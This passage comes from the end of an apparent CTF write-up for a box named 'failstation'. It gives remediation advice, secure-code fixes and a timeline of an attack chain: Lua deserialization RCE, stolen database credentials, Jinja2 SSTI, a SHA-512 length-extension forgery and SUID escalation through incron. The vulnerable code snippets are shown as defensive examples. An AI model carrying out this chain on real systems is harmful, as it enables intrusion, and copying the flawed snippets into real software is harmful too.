2. The leaderboard service renders the `display_name` column through Jinja2 instead of plain string formatting, so any value that reaches that column — including one written through a leaked database credential — can be a live SSTI payload.
3. The firmware updater authenticates manifests with `sha512(key + manifest)` rather than HMAC. That construction is provably breakable: anyone holding one valid signed file can extend it with attacker-controlled fields and compute a matching signature without ever learning the key.

No single bug here is catastrophic by itself, but each one hands the attacker exactly what they need to clear the next: code execution gets database access, database access gets a template injection, and the template injection reaches a service account positioned to forge root-level firmware updates.

## 7. How to Prevent It (Defense Perspective)

### Remediation Recommendations

| Priority | Fix | Type | Effort |
|---|---|---|---|
| [CRITICAL]Immediate | Run save "logic" in a restricted Lua sandbox with no `os`/`io` access, or drop server-side Lua execution for saves entirely | Fix | Medium |
| [CRITICAL]Immediate | Never render a stored string through a template engine; use plain string formatting for `display_name` and anything else from the database | Fix | Low |
| [CRITICAL]Immediate | Replace the manifest's `sha512(key + manifest)` signature with real HMAC — exactly like the firmware signature already does | Fix | Low |
| [HIGH]Short-term | Reject manifests containing more than one JSON object instead of parsing the last `{` found in the file | Hardening | Low |
| [HIGH]Short-term | Run `fw-verify` with reduced privileges, and restrict which groups can write into incron-watched directories | Hardening | Medium |
| [MEDIUM]Long-term | Move database credentials out of plaintext process environment variables and into a secrets manager | Architecture | Medium |

**Secure code examples:**

```python
# Vulnerable: secret-prefix hash, breakable with a length-extension attack
want = hashlib.sha512(key + manifest).hexdigest()

# Fixed: real HMAC construction
want = hmac.new(key, manifest, hashlib.sha512).hexdigest()
```

```python
# Vulnerable: display_name rendered through a template engine
rendered = jinja2.Template(f"#{rank} {display_name} — {score} pts").render()

# Fixed: display_name treated as data, never as template code
rendered = f"#{rank} {display_name} — {score} pts"
```

## 8. Key Takeaways

- ✅ A "static" website that ships a downloadable client is worth reverse-engineering — hidden virtual hosts, APIs, and custom protocols are often only visible from inside the binary.
- ✅ A deserializer that evaluates embedded Lua, templates, or other logic with OS access is a code-execution primitive, not a parsing detail.
- ✅ Any string column in a database is effectively attacker-controlled the moment there is any path to write it — never feed that kind of value into a template renderer.
- ✅ `hash(secret + data)` is not a signature scheme. Only `hmac.new()` (or an equivalent MAC construction) resists length-extension attacks.
- ✅ A root-owned cron or incron job watching a directory that a lower-privileged group can write to is a privilege escalation path, not a convenience feature.

## 9. Short Timeline

*Note: exact timestamps were not captured for every step during testing; the stages below reflect the logical order of operations rather than wall-clock time.*

| Stage | Activity |
|---|---|
| Recon | Nmap confirms only SSH and HTTP are open |
| Web enumeration | feroxbuster and manual browsing surface `/downloads/failstation-client` and a hidden `/api/` backend |
| Binary analysis | Reversing the client reveals the `fsn` vhost and the FSSV save format |
| Foothold | A forged FSSV save with a Lua payload gives a shell as `www-data` |
| Credential discovery | MySQL credentials recovered from the `fsn` process environment |
| Lateral movement | Jinja2 SSTI via `leaderboard.display_name` gives a shell as `fs-leaderboard` |
| Privilege escalation | SHA-512 length-extension attack forges a signed firmware update |
| Root | incron runs `fw-verify` as root, which sets the SUID bit on `/bin/bash` |

## References

1. OWASP. *Server-Side Template Injection*. https://owasp.org/www-community/Server_Side_Template_Injection
2. PortSwigger. *Server-side template injection*. https://portswigger.net/web-security/server-side-template-injection
3. Wikipedia. *Length extension attack*. https://en.wikipedia.org/wiki/Length_extension_attack
4. MITRE. *CWE-502: Deserialization of Untrusted Data*. https://cwe.mitre.org/data/definitions/502.html
5. `incron(5)` / `incrontab(5)` manual pages — filesystem-event-based cron daemon documentation.
